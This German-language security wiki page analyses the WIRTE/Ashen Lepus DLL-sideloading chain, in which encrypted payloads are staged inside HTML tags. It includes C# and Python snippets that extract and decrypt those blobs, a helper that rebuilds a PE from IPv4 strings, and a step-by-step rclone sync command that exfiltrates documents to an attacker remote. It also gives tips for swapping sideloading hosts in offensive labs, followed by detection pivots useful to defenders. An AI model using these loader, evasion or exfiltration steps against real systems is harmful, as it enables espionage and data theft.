# <span class="translation-source-anchor" id="advanced-dll-side-loading-with-html-embedded-payload-staging"></span>Erweitertes DLL-Sideloading mit HTML-eingebettetem Payload-Staging

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tradecraft-overview"></span>Überblick über die Vorgehensweise

Ashen Lepus (auch bekannt als WIRTE) setzte ein wiederholbares Muster ein, das DLL-Sideloading, gestaffelte HTML-Payloads und modulare .NET-Backdoors kombiniert, um sich in diplomatischen Netzwerken im Nahen Osten festzusetzen. Die Technik lässt sich von jedem Angreifer wiederverwenden, da sie auf Folgendem beruht:<sup>[[1]](#references)</sup>

- **Social Engineering mit Archiven**: In harmlos wirkenden PDFs werden die Ziele angewiesen, ein RAR-Archiv von einer Filesharing-Website herunterzuladen. Das Archiv enthält eine echt wirkende Dokumentenanzeige-EXE, eine bösartige DLL mit dem Namen einer vertrauenswürdigen Bibliothek (z. B. `netutils.dll`, `srvcli.dll`, `dwampi.dll`, `wtsapi32.dll`) und eine Täuschungsdatei `Document.pdf`.
- **Missbrauch der DLL-Suchreihenfolge**: Das Opfer doppelklickt auf die EXE, Windows löst den DLL-Import aus dem aktuellen Verzeichnis auf und der bösartige Loader (AshenLoader) wird im vertrauenswürdigen Prozess ausgeführt, während das Täuschungs-PDF geöffnet wird, um keinen Verdacht zu erregen.
- **Staging mit systemeigenen Tools**: Jede spätere Phase (AshenStager → AshenOrchestrator → Module) bleibt bis zum benötigten Zeitpunkt von der Festplatte fern und wird als verschlüsselte Blobs bereitgestellt, die in ansonsten harmlosen HTML-Antworten verborgen sind.

## <span class="translation-source-anchor" id="multi-stage-side-loading-chain"></span>Mehrstufige Sideloading-Kette

1. **Täuschungs-EXE → AshenLoader**: Die EXE lädt AshenLoader per Sideloading, der Informationen über den Host sammelt, diese mit AES-CTR verschlüsselt und sie in wechselnden Parametern wie `token=`, `id=`, `q=` oder `auth=` per POST an API-artige Pfade (z. B. `/api/v2/account`) sendet.<sup>[[1]](#references)</sup>
2. **HTML-Extraktion**: Der C2 verrät die nächste Phase nur, wenn die Geolokalisierung der Client-IP auf die Zielregion verweist und der `User-Agent` zum Implantat passt, wodurch Sandboxes ausgebremst werden. Sind die Prüfungen erfolgreich, enthält der HTTP-Body einen `<headerp>...</headerp>`-Blob mit der Base64-/AES-CTR-verschlüsselten AshenStager-Payload.
3. **Zweites Sideloading**: AshenStager wird zusammen mit einer weiteren legitimen Binärdatei bereitgestellt, die `wtsapi32.dll` importiert. Die in die Binärdatei injizierte bösartige Kopie ruft weiteres HTML ab und extrahiert diesmal `<article>...</article>`, um AshenOrchestrator wiederherzustellen.
4. **AshenOrchestrator**: ein modularer .NET-Controller, der eine Base64-kodierte JSON-Konfiguration decodiert. Die Felder `tg` und `au` der Konfiguration werden verkettet/gehasht und ergeben so den AES-Schlüssel, der `xrk` entschlüsselt. Die resultierenden Bytes dienen als XOR-Schlüssel für jedes anschließend abgerufene Modul-Blob.
5. **Modulbereitstellung**: Jedes Modul wird über HTML-Kommentare beschrieben, die den Parser zu einem beliebigen Tag umleiten und so statische Regeln aushebeln, die nur nach `<headerp>` oder `<article>` suchen. Zu den Modulen gehören Persistenz (`PR*`), Deinstallationsprogramme (`UN*`), Aufklärung (`SN`), Bildschirmaufnahmen (`SCT`) und Dateierkundung (`FE`).

### <span class="translation-source-anchor" id="html-container-parsing-pattern"></span>Muster für das Parsen von HTML-Containern

```csharp
var tag = Regex.Match(html, "<!--\s*TAG:\s*<(.*?)>\s*-->").Groups[1].Value;
var base64 = Regex.Match(html, $"<{tag}>(.*?)</{tag}>", RegexOptions.Singleline).Groups[1].Value;
var aesBytes = AesCtrDecrypt(Convert.FromBase64String(base64), key, nonce);
var module = XorBytes(aesBytes, xorKey);
LoadModule(JsonDocument.Parse(Encoding.UTF8.GetString(module)));
```

Selbst wenn Verteidiger ein bestimmtes Element blockieren oder entfernen, muss der Angreifer nur das im HTML-Kommentar angegebene Tag ändern, um die Bereitstellung fortzusetzen.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="quick-extraction-helper-python"></span>Hilfsprogramm zur schnellen Extraktion (Python)

```python
import base64, re, requests

html = requests.get(url, headers={"User-Agent": ua}).text
tag = re.search(r"<!--\s*TAG:\s*<(.*?)>\s*-->", html, re.I).group(1)
b64 = re.search(fr"<{tag}>(.*?)</{tag}>", html, re.S | re.I).group(1)
blob = base64.b64decode(b64)
# decrypt blob with AES-CTR, then XOR if required
```

## <span class="translation-source-anchor" id="html-staging-evasion-parallels"></span>Parallelen zur Umgehungserkennung durch HTML-Staging

Aktuelle Forschung zum HTML-Smuggling (Talos) hebt Payloads hervor, die als Base64-Zeichenfolgen in `<script>`-Blöcken von HTML-Anhängen verborgen und zur Laufzeit mit JavaScript decodiert werden.<sup>[[2]](#references)</sup> Derselbe Trick lässt sich für C2-Antworten wiederverwenden: verschlüsselte Blobs in einem Script-Tag (oder einem anderen DOM-Element) bereitstellen und sie vor AES/XOR im Speicher decodieren, sodass die Seite wie gewöhnliches HTML aussieht. Talos zeigt außerdem mehrschichtige Verschleierung (Umbenennung von Bezeichnern sowie Base64/Caesar/AES) in Script-Tags, die sich problemlos auf HTML-gestagte C2-Blobs übertragen lässt.<sup>[[2]](#references)</sup> Ein späterer Talos-Bericht zum **Salzen verborgener Texte** ist hier ebenfalls relevant: Es reicht, Base64 mit irrelevanten HTML-Kommentaren oder Leerraum zu unterbrechen, um einfache Regex-Extraktoren auszutricksen, während die Rekonstruktion im Browser trivial bleibt.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="recent-variant-notes-2024-2025"></span>Hinweise zu neueren Varianten (2024–2025)

- Check Point beobachtete 2024 WIRTE-Kampagnen, die weiterhin auf Sideloading über Archive setzten, aber `propsys.dll` (stagerx64) als erste Phase verwendeten. Der Stager decodiert die nächste Payload mit Base64 + XOR (Schlüssel `53`), sendet HTTP-Anfragen mit einem fest kodierten `User-Agent` und extrahiert verschlüsselte Blobs, die zwischen HTML-Tags eingebettet sind. In einem Zweig wurde die nächste Stufe aus einer langen Liste eingebetteter IP-Zeichenfolgen rekonstruiert, die mit `RtlIpv4StringToAddressA` decodiert und anschließend zu den Payload-Bytes verkettet wurden.<sup>[[3]](#references)</sup>
- OWN-CERT dokumentierte frühere WIRTE-Tools, bei denen der per DLL-Sideloading geladene Dropper `wtsapi32.dll` Zeichenfolgen mit Base64 + TEA schützte und den DLL-Namen selbst als Entschlüsselungsschlüssel verwendete. Anschließend verschleierte er Host-Identifikationsdaten per XOR/Base64, bevor er sie an den C2-Server sendete.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="reconstructing-ip-encoded-stages"></span>Rekonstruktion IP-kodierter Stufen

Der WIRTE-Zweig von 2024 mit `propsys.dll` zeigt, dass die nächste PE-Datei nicht als ein zusammenhängender HTML-Block vorliegen muss. Der Loader kann die Bytes der nächsten Stufe als Zeichenfolgen im IPv4-Punktformat ablegen und sie mit `RtlIpv4StringToAddressA` wieder zusammensetzen, ein Muster, das eng mit der **IPfuscation** -Technik von Hive verwandt ist.<sup>[[3]](#references)[[5]](#references)</sup> Operativ ist das nützlich, wenn der Akteur möchte, dass die HTML-Seite scheinbar harmlose IOCs oder Konfigurationsdaten statt einer offensichtlichen Base64-Payload enthält.

```python
import pathlib, re, socket

text = pathlib.Path("stage.txt").read_text(encoding="utf-8")
ips = re.findall(r'((?:\d{1,3}\.){3}\d{1,3})', text)
blob = b"".join(socket.inet_aton(ip) for ip in ips)
pathlib.Path("stage.bin").write_bytes(blob)
```

Beginnen die wiederhergestellten Bytes mit `MZ`, hast du wahrscheinlich die nächste PE-Datei direkt rekonstruiert. Falls nicht, achte auf eine vorangestellte XOR-/Base64-Ebene oder kleine Trennzeichenblöcke zwischen den Adressen.

## <span class="translation-source-anchor" id="swappable-dll-names--host-rotation"></span>Austauschbare DLL-Namen und Host-Rotation

Eine wesentliche Eigenschaft dieses Musters ist, dass das **HTML-/AES-/XOR-Staging-Backend unverändert bleiben kann, während sich nur das Sideloading-Paar ändert**. WIRTE wechselte im Laufe mehrerer Kampagnen zwischen `netutils.dll`, `srvcli.dll`, `dwampi.dll`, `wtsapi32.dll` und `propsys.dll`. Das ist nützlich, weil:<sup>[[1]](#references)[[3]](#references)</sup>

- `propsys.dll` und `wtsapi32.dll` sind unauffällige Windows-DLL-Namen, die Verteidiger in `%System32%` / `%SysWOW64%` erwarten.
- Öffentliche Kataloge wie **HijackLibs** erfassen bereits viele Binärdateien, die diese DLL-Namen aus einem kopierten Anwendungsverzeichnis laden. So erhalten Operatoren Ersatz-Hosts, ohne den Stager neu entwickeln zu müssen.
- Nur die Exportoberfläche muss für jeden Host angepasst werden. Der HTML-Parser, die AES-/XOR-Routinen und der Modullader lassen sich normalerweise unverändert in eine Proxy-DLL mit Weiterleitung übertragen.

Für offensive Laborarbeit bedeutet das, dass du das Problem in zwei Teile aufteilen kannst: **(1) einen stabilen, signierten Host finden, der den gewählten DLL-Namen lokal auflöst** und **(2) dieselbe Loader-Logik für gestagtes HTML hinter dieser DLL wiederverwenden**.

## <span class="translation-source-anchor" id="crypto--c2-hardening"></span>Kryptografie und Härtung des C2

- **Überall AES-CTR**: Aktuelle Loader betten 256-Bit-Schlüssel sowie Nonces ein (z. B. `{9a 20 51 98 ...}`) und ergänzen optional vor oder nach der Entschlüsselung eine XOR-Ebene, die Zeichenfolgen wie `msasn1.dll` verwendet.<sup>[[1]](#references)</sup>
- **Variationen beim Schlüsselmaterial**: Frühere Loader schützten eingebettete Zeichenfolgen mit Base64 + TEA. Der Entschlüsselungsschlüssel wurde dabei aus dem Namen der schädlichen DLL abgeleitet (z. B. `wtsapi32.dll`).<sup>[[4]](#references)</sup>
- **Getrennte Infrastruktur und Tarnung durch Subdomains**: Staging-Server sind nach Tools getrennt, über verschiedene ASNs verteilt und teils hinter legitim wirkenden Subdomains geschaltet, sodass die Enttarnung einer Stufe nicht den Rest offenlegt.
- **Getarnte Aufklärung**: Die erfassten Daten umfassen jetzt auch Auflistungen der Program-Files-Verzeichnisse, um wertvolle Anwendungen aufzuspüren, und werden vor dem Verlassen des Hosts stets verschlüsselt.
- **Wechselnde URIs**: Abfrageparameter und REST-Pfade ändern sich von Kampagne zu Kampagne (`/api/v1/account?token=` → `/api/v2/account?auth=`), wodurch unflexible Erkennungsregeln ungültig werden.
- **Festgelegter User-Agent und sichere Weiterleitungen**: Die C2-Infrastruktur antwortet nur auf exakt übereinstimmende UA-Zeichenfolgen und leitet andernfalls auf harmlose Nachrichten- oder Gesundheitsseiten weiter, um unauffällig zu bleiben.
- **Gesteuerte Auslieferung**: Server sind geografisch abgeschottet und antworten nur echten Implantaten. Nicht zugelassene Clients erhalten unverdächtiges HTML.

## <span class="translation-source-anchor" id="persistence--execution-loop"></span>Persistenz- und Ausführungsschleife

AshenStager legt geplante Aufgaben an, die sich als Windows-Wartungsaufgaben tarnen und über `svchost.exe` ausgeführt werden, zum Beispiel:<sup>[[1]](#references)</sup>

- `C:\Windows\System32\Tasks\Windows\WindowsDefenderUpdate\Windows Defender Updater`
- `C:\Windows\System32\Tasks\Windows\WindowsServicesUpdate\Windows Services Updater`
- `C:\Windows\System32\Tasks\Automatic Windows Update`

Diese Aufgaben starten die Sideloading-Kette beim Systemstart oder in regelmäßigen Abständen neu und stellen so sicher, dass AshenOrchestrator neue Module anfordern kann, ohne erneut auf die Festplatte zugreifen zu müssen.

## <span class="translation-source-anchor" id="using-benign-sync-clients-for-exfiltration"></span>Exfiltration über legitime Synchronisierungsclients

Die Angreifer platzieren diplomatische Dokumente mithilfe eines dedizierten Moduls unter `C:\Users\Public` (für alle Benutzer lesbar und unverdächtig) und laden anschließend die legitime Binärdatei [Rclone](https://rclone.org/) herunter, um dieses Verzeichnis mit dem Speicher der Angreifer zu synchronisieren. Unit42 zufolge wurde dieser Akteur erstmals bei der Verwendung von Rclone zur Exfiltration beobachtet. Das entspricht dem allgemeinen Trend, legitime Synchronisierungstools zu missbrauchen, um sich im normalen Datenverkehr zu tarnen:<sup>[[1]](#references)</sup>

1. **Bereitstellen**: Zieldateien nach `C:\Users\Public\{campaign}\` kopieren/sammeln.
2. **Konfigurieren**: Eine Rclone-Konfiguration bereitstellen, die auf einen von den Angreifern kontrollierten HTTPS-Endpunkt verweist (z. B. `api.technology-system[.]com`).
3. **Synchronisieren**: `rclone sync "C:\Users\Public\campaign" remote:ingest --transfers 4 --bwlimit 4M --quiet` ausführen, damit der Datenverkehr wie normale Cloud-Backups aussieht.

Da Rclone häufig für legitime Backup-Abläufe verwendet wird, müssen Verteidiger auf ungewöhnliche Ausführungen achten (neue Binärdateien, ungewöhnliche Remotes oder plötzliche Synchronisierungen von `C:\Users\Public`).

## <span class="translation-source-anchor" id="detection-pivots"></span>Ansatzpunkte für die Erkennung

- **Signierte Prozesse** melden, die unerwartet DLLs aus benutzerschreibbaren Pfaden laden (Procmon-Filter + `Get-ProcessMitigation -Module`), insbesondere wenn die DLL-Namen `netutils`, `srvcli`, `dwampi`, `wtsapi32` oder `propsys` enthalten.<sup>[[6]](#references)</sup>
- Verdächtige HTTPS-Antworten auf **große Base64-Blöcke untersuchen, die in ungewöhnliche Tags eingebettet** oder durch Kommentare mit `<!-- TAG: <xyz> -->` abgegrenzt sind.
- HTML zunächst normalisieren: **Kommentare entfernen und Leerraum zusammenfassen, bevor Base64 extrahiert wird**, da Umgehungstechniken mit versteckter Textsalzung Payloads über Kommentargrenzen hinweg aufteilen können.
- Die HTML-Suche auf **Base64-Zeichenfolgen in `<script>`-Blöcken** ausweiten (eine Bereitstellung nach Art von HTML-Smuggling), die vor der AES-/XOR-Verarbeitung durch JavaScript dekodiert werden.
- Nach wiederholten Aufrufen von **`RtlIpv4StringToAddressA` mit anschließendem Zusammensetzen von Puffern** suchen, insbesondere wenn es sich bei den umgebenden Zeichenfolgen um lange IPv4-Listen statt um echte Netzwerkziele handelt.
- Nach **geplanten Aufgaben** suchen, die `svchost.exe` mit Argumenten ausführen, die nicht zu einem Dienst gehören, oder auf Dropper-Verzeichnisse verweisen.
- **C2-Weiterleitungen** nachverfolgen, die Payloads nur für exakt passende `User-Agent`-Zeichenfolgen zurückgeben und andernfalls auf legitime Nachrichten-/Gesundheitsdomains weiterleiten.
- Auf **Rclone** -Binärdateien außerhalb von IT-verwalteten Speicherorten, neue `rclone.conf`-Dateien oder Synchronisierungsaufträge achten, die Daten aus Bereitstellungsverzeichnissen wie `C:\Users\Public` abrufen.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Die Hamas-nahe Gruppe Ashen Lepus zielt mit der neuen AshTag-Malware-Suite auf diplomatische Einrichtungen im Nahen Osten](https://unit42.paloaltonetworks.com/hamas-affiliate-ashen-lepus-uses-new-malware-suite-ashtag/)
- [2] [Zwischen den Tags verborgen: Einblicke in Umgehungstechniken beim HTML-Smuggling](https://blog.talosintelligence.com/hidden-between-the-tags-insights-into-evasion-techniques-in-html-smuggling/)
- [3] [Der Hamas-nahe Bedrohungsakteur WIRTE setzt seine Operationen im Nahen Osten fort und geht zu störenden Aktivitäten über](https://research.checkpoint.com/2024/hamas-affiliated-threat-actor-expands-to-disruptive-activity/)
- [4] [WIRTE: Auf der Suche nach verlorener Zeit](https://www.own.security/en/ressources/blog/wirte-analyse-campagne-cyber-own-cert)
- [5] [Hive-Ransomware setzt neuartige IP-Verschleierungstechnik ein, um Erkennung zu vermeiden](https://www.sentinelone.com/blog/hive-ransomware-deploys-novel-ipfuscation-technique/)
- [6] [Mögliches Sideloading von System-DLLs aus nicht zum System gehörenden Speicherorten](https://detection.fyi/sigmahq/sigma/windows/image_load/image_load_side_load_from_non_system_location/)
- [7] [E-Mail-Bedrohungen mit versteckter Textsalzung würzen](https://blog.talosintelligence.com/seasoning-email-threats-with-hidden-text-salting/)

{{#include ../../../banners/hacktricks-training.md}}
